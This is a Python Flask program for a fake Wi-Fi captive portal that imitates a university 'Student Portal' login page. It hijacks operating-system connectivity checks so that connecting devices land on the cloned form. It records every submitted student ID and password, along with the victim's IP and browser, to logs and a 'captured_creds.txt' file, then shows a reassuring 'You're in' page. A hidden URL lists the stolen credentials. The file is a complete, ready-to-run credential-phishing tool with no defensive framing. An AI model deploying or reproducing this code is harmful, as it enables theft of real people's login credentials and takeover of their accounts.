from flask import Flask, redirect, request, render_template_string, send_from_directory
import datetime, os

app = Flask(__name__)

LOG_FILE = os.path.join(os.path.dirname(__file__), "captured_creds.txt")
LOGO_FILE = os.path.join(os.path.dirname(__file__), "logo.png")

# Optional secret token for viewing creds in browser
ADMIN_TOKEN = "9191"

PORTAL_HTML = """
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Student Portal | Login</title>
<style>
  * { box-sizing: border-box; }
  body {
    margin: 0; padding: 0;
    font-family: Arial, Helvetica, sans-serif;
    background-color: #f2f2f2;
    color: #333;
    display: flex;
    flex-direction: column;
    align-items: center;
    min-height: 100vh;
  }
  .card {
    background: #ffffff;
    width: 380px;
    max-width: 95vw;
    margin-top: 10px;
    padding: 35px 34px 30px;
    box-shadow: 0 1px 4px rgba(0,0,0,0.08);
    text-align: center;
  }
  .logo-container {
    width: 115px;
    height: 115px;
    margin: 0 auto 12px;
    display: flex;
    align-items: center;
    justify-content: center;
  }
  .logo-container img {
    width: 115px;
    height: 115px;
    object-fit: contain;
  }
  .logo-fallback {
    width: 110px; height: 110px;
    border-radius: 50%;
    background: #fff;
    box-shadow: 0 2px 8px rgba(0,0,0,0.15);
    display: flex; align-items: center; justify-content: center;
  }
  h1 {
    font-size: 26px;
    font-weight: 400;
    color: #3b3b3b;
    margin: 10px 0 28px;
  }
  .form-group {
    margin-bottom: 22px;
    text-align: left;
  }
  .input-box {
    border: 1px solid #c8c8c8;
    border-radius: 4px;
    overflow: hidden;
    background: #fff;
  }
  .input-box input {
    width: 100%;
    padding: 12px 12px;
    border: none;
    border-bottom: 1px solid #c8c8c8;
    font-size: 15px;
    outline: none;
    display: block;
  }
  .input-box input:last-child {
    border-bottom: none;
  }
  .input-box input::placeholder {
    color: #888;
  }
  .btn-login {
    width: 100%;
    padding: 11px;
    background-color: #d44618;
    color: #fff;
    border: none;
    border-radius: 4px;
    font-size: 16px;
    cursor: pointer;
    margin-bottom: 16px;
  }
  .btn-login:hover {
    background-color: #b83b12;
  }
  .links {
    text-align: left;
    font-size: 13.5px;
    line-height: 1.8;
  }
  .links a {
    color: #d44618;
    text-decoration: none;
  }
  .links a:hover {
    text-decoration: underline;
  }
  .icon {
    display: inline-block;
    margin-right: 5px;
    font-weight: bold;
  }
  .error-msg {
    background: #fdecea;
    color: #b71c1c;
    border: 1px solid #f5c6cb;
    padding: 8px;
    border-radius: 4px;
    font-size: 13px;
    margin-bottom: 15px;
  }
  .footer {
    margin-top: 22px;
    text-align: center;
    font-size: 11px;
    color: #555;
    line-height: 1.7;
  }
  .footer p {
    margin: 2px 0;
  }
</style>
</head>
<body>

  <div class="card">
    <div class="logo-container">
      {% if has_logo %}
        <img src="/logo.png" alt="University Logo">
      {% else %}
        <div class="logo-fallback">
          <svg width="90" height="90" viewBox="0 0 100 100">
            <circle cx="50" cy="50" r="44" fill="none" stroke="#e0e0e0" stroke-width="6"/>
            <path d="M 22 32 A 42 42 0 0 1 78 32" fill="none" stroke="#e06b10" stroke-width="8" stroke-linecap="round"/>
            <path d="M 28 36 A 32 32 0 1 0 72 36" fill="none" stroke="#333" stroke-width="10" stroke-linecap="round"/>
          </svg>
        </div>
      {% endif %}
    </div>

    <h1>Student Portal</h1>

    {% if error %}
      <div class="error-msg">{{ error }}</div>
    {% endif %}

    <form method="POST" action="/login">
      <div class="form-group">
        <div class="input-box">
          <input name="username" type="text" placeholder="Student ID" autocomplete="off" required>
          <input name="password" type="password" placeholder="Password" autocomplete="off" required>
        </div>
      </div>

      <button class="btn-login" type="submit">Login</button>
    </form>

    <div class="links">
      <div><a href="/forgot"><span class="icon">?</span>Forgot your password? Click here</a></div>
      <div style="margin-top:8px;"><a href="/email"><span class="icon">✉</span>Check email</a></div>
    </div>
  </div>

  <div class="footer">
    <p>Student Portal 2026</p>
    <p>Promoting Global Knowledge since 1992</p>
  </div>

</body>
</html>
"""

CONNECTED_HTML = """
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>You're in</title>
<style>
  body {
    margin: 0; font-family: Arial, Helvetica, sans-serif;
    background-color: #f2f2f2;
    display: flex; align-items: center; justify-content: center;
    min-height: 100vh;
  }
  .box {
    background: #fff; padding: 40px 35px; border-radius: 6px;
    box-shadow: 0 2px 10px rgba(0,0,0,0.1); text-align: center;
    width: 360px; max-width: 90vw;
  }
  .check {
    width: 60px; height: 60px; border-radius: 50%;
    background: #e8f5e9; color: #2e7d32;
    display: flex; align-items: center; justify-content: center;
    font-size: 32px; margin: 0 auto 18px;
  }
  h2 { margin: 0 0 10px; color: #333; font-size: 22px; font-weight: 500; }
  p { color: #666; font-size: 14px; margin: 0; }
</style>
</head>
<body>
  <div class="box">
    <div class="check">✓</div>
    <h2>You're in</h2>
    <p>You can now browse the internet safely.</p>
  </div>
</body>
</html>
"""

@app.route('/logo.png')
def serve_logo():
    if os.path.exists(LOGO_FILE):
        return send_from_directory(os.path.dirname(__file__), 'logo.png')
    return '', 404

# Captive portal probes
@app.route('/')
@app.route('/generate_204')
@app.route('/hotspot-detect.html')
@app.route('/ncsi.txt')
@app.route('/connecttest.txt')
def captive_portal():
    return redirect('/portal.html', code=302)

@app.route('/portal/')
@app.route('/portal.html')
def portal():
    return render_template_string(PORTAL_HTML, error=None, has_logo=os.path.exists(LOGO_FILE))

@app.route('/login', methods=['POST'])
def login():
    username = request.form.get('username', '').strip()
    password = request.form.get('password', '')
    ip = request.remote_addr
    ua = request.headers.get('User-Agent', '')
    ts = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')

    entry = f"[{ts}] IP={ip} USER={username} PASS={password} UA={ua}"

    # 1. Print to Render logs (Option 1)
    print(f"CAPTURED -> {entry}", flush=True)

    # 2. Save to file
    try:
        with open(LOG_FILE, 'a', encoding='utf-8') as f:
            f.write(entry + "\n")
    except Exception as e:
        print(f"File log error: {e}", flush=True)

    return render_template_string(CONNECTED_HTML)

# Secret admin viewer: /view-creds-9191
@app.route('/view-creds-' + ADMIN_TOKEN)
def view_creds():
    if os.path.exists(LOG_FILE):
        with open(LOG_FILE, 'r', encoding='utf-8') as f:
            content = f.read()
        if not content.strip():
            content = "No credentials captured yet."
    else:
        content = "No credentials captured yet."
    return f"<html><body style='font-family:monospace;padding:20px;'><h2>Captured Credentials</h2><pre>{content}</pre></body></html>"

@app.route('/forgot')
@app.route('/email')
def dummy_links():
    return redirect('/portal.html')

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8080, debug=False)
